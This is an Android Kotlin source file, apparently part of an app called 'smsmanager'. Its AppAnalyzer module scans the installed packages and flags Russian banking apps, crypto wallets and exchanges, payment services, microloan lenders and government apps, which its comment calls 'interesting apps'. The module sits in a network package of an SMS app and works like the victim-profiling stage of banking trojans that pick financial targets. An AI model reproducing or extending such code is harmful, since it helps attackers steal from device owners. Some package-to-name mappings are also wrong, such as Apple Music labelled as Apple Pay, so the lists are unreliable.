package com.app.smsmanager.network

import android.content.Context
import android.content.pm.PackageManager
import android.util.Log

/**
 * Анализатор установленных приложений
 * Определяет банки, маркетплейсы, криптовалюты и другие интересные приложения
 */
object AppAnalyzer {

    private const val TAG = "AppAnalyzer"

    // Банковские приложения
    private val BANKS = mapOf(
        "ru.sberbankmobile" to "🟢 Сбербанк",
        "ru.sberbank.sberbankir" to "🟢 Сбербанк IR",
        "ru.tinkoff.android" to "🟡 Т-Банк",
        "com.idamob.tinkoff.android" to "🟡 Т-Банк",
        "ru.alfabank.mobile.android" to "🔴 Альфа-Банк",
        "ru.vtb24.mobilebanking.android" to "🔵 ВТБ",
        "ru.gazprombank.android" to "🔵 Газпромбанк",
        "ru.raiffeisennews" to "🟡 Райффайзен",
        "com.openbank" to "🟠 Открытие",
        "ru.rosbank.android" to "🔴 Росбанк",
        "com.psbank.mobile" to "🟠 ПСБ",
        "ru.mtsbank.mtsb.mtsmoneyandroid" to "🔴 МТС Банк",
        "ru.otp.app" to "🟢 ОТП Банк",
        "com.bspb.android" to "🔵 БСП Банк",
        "ru.rshb.mbank" to "🟢 Россельхозбанк",
        "ru.sovcomcard.halva.v1" to "🟣 Халва",
        "ru.yoomoney.wallet" to "🟣 ЮMoney",
        "ru.ozonbank.app" to "🔵 Озон Банк",
        "com.yandex.bank" to "🔴 Яндекс Банк",
        "ru.modulbank.client" to "🟢 Модуль Банк",
        "ru.tochka.bank.client" to "🔴 Точка",
        "com.homecredit.android" to "🔴 Хоум Кредит"
    )

    // Маркетплейсы и магазины
    private val MARKETPLACES = mapOf(
        "ru.ozon.app.android" to "🔵 Ozon",
        "ru.beru.android" to "🟣 Яндекс Маркет",
        "com.alibaba.aliexpresshd" to "🔴 AliExpress",
        "ru.wildberries.ru" to "🟣 Wildberries",
        "com.avito.android" to "🟢 Avito",
        "ru.youla" to "🔵 Юла",
        "com.vkontakte.market" to "🔵 VK Маркет",
        "ru.lamoda.android" to "⚫ Lamoda",
        "com.sdvor.store" to "🟢 СберМегаМаркет",
        "ru.kazanexpress.app" to "🔴 KazanExpress",
        "ru.goods.goodsapp" to "🟢 Goods",
        "com.joom" to "🟠 Joom"
    )

    // Крипто-кошельки и биржи
    private val CRYPTO = mapOf(
        "com.binance.dev" to "🟡 Binance",
        "com.bybit.app" to "🟠 Bybit",
        "com.okex.android" to "⚫ OKX",
        "io.exmo.app" to "🔵 EXMO",
        "com.bitfinex.mobileapp" to "🟢 Bitfinex",
        "com.kraken.kraken" to "🟣 Kraken",
        "co.coinbase.android" to "🔵 Coinbase",
        "org.toshi" to "🔵 Coinbase Wallet",
        "com.wallet.crypto.trustapp" to "🔵 Trust Wallet",
        "com.atomicwallet" to "⚫ Atomic Wallet",
        "com.exodus.exodus" to "🟣 Exodus",
        "com.zelcore.android" to "🟢 Zelcore",
        "io.metamask" to "🟠 MetaMask",
        "piuk.blockchain.android" to "🔵 Blockchain Wallet",
        "com.tongapp.android" to "🔵 TON Wallet",
        "com.payeer" to "🔵 Payeer"
    )

    // Платежные системы
    private val PAYMENTS = mapOf(
        "ru.mw" to "🟣 СБП",
        "com.google.android.apps.walletnfcrel" to "⚫ Google Pay",
        "com.samsung.android.spay" to "🔵 Samsung Pay",
        "com.apple.android.music" to "⚫ Apple Pay",
        "com.webmoney.my" to "🔵 WebMoney",
        "com.qiwi.qiwiwallet" to "🟠 QIWI",
        "money.payoneer.com" to "🟢 Payoneer",
        "com.paypal.android.p2pmobile" to "🔵 PayPal",
        "ru.mts.pay" to "🔴 МТС Pay",
        "ru.beeline.services" to "🟡 Beeline Pay"
    )

    // МФО и займы
    private val MFO = mapOf(
        "ru.turbozaim.application" to "Турбозайм",
        "ru.ekapusta.mobileapp" to "Екапуста",
        "com.webbankir" to "Веб-Банкир",
        "ru.dozarplaty" to "До зарплаты",
        "com.moneyman.app" to "MoneyMan",
        "ru.zaimer" to "Займер",
        "com.vivus.ru" to "Vivus",
        "ru.migcredit.app" to "МигКредит",
        "com.creditplus" to "CreditPlus"
    )

    // Госуслуги и важные сервисы
    private val GOV_SERVICES = mapOf(
        "ru.gosuslugi.pos" to "🇷🇺 Госуслуги",
        "ru.fns.lkfl" to "💼 Налоги ФЛ",
        "ru.fns.lkul" to "💼 Налоги ЮЛ",
        "ru.pfrf.client" to "👴 ПФР",
        "ru.roskazna.gmp" to "🏛 ГИС ГМП"
    )

    data class AnalysisResult(
        val banks: List<String>,
        val marketplaces: List<String>,
        val crypto: List<String>,
        val payments: List<String>,
        val mfo: List<String>,
        val govServices: List<String>
    ) {
        fun isEmpty(): Boolean = banks.isEmpty() && marketplaces.isEmpty() &&
                crypto.isEmpty() && payments.isEmpty() && mfo.isEmpty() && govServices.isEmpty()
    }

    /**
     * Анализирует установленные приложения
     */
    fun analyze(context: Context): AnalysisResult {
        val pm = context.packageManager
        val installedApps = try {
            pm.getInstalledPackages(0).map { it.packageName }.toSet()
        } catch (e: Exception) {
            Log.e(TAG, "Error getting installed packages: ${e.message}")
            emptySet()
        }

        Log.d(TAG, "Found ${installedApps.size} installed apps")

        val foundBanks = mutableListOf<String>()
        val foundMarketplaces = mutableListOf<String>()
        val foundCrypto = mutableListOf<String>()
        val foundPayments = mutableListOf<String>()
        val foundMfo = mutableListOf<String>()
        val foundGov = mutableListOf<String>()

        installedApps.forEach { packageName ->
            BANKS[packageName]?.let { foundBanks.add(it) }
            MARKETPLACES[packageName]?.let { foundMarketplaces.add(it) }
            CRYPTO[packageName]?.let { foundCrypto.add(it) }
            PAYMENTS[packageName]?.let { foundPayments.add(it) }
            MFO[packageName]?.let { foundMfo.add(it) }
            GOV_SERVICES[packageName]?.let { foundGov.add(it) }
        }

        Log.d(TAG, "Found: banks=${foundBanks.size}, marketplaces=${foundMarketplaces.size}, crypto=${foundCrypto.size}")

        return AnalysisResult(
            banks = foundBanks.sorted(),
            marketplaces = foundMarketplaces.sorted(),
            crypto = foundCrypto.sorted(),
            payments = foundPayments.sorted(),
            mfo = foundMfo.sorted(),
            govServices = foundGov.sorted()
        )
    }
}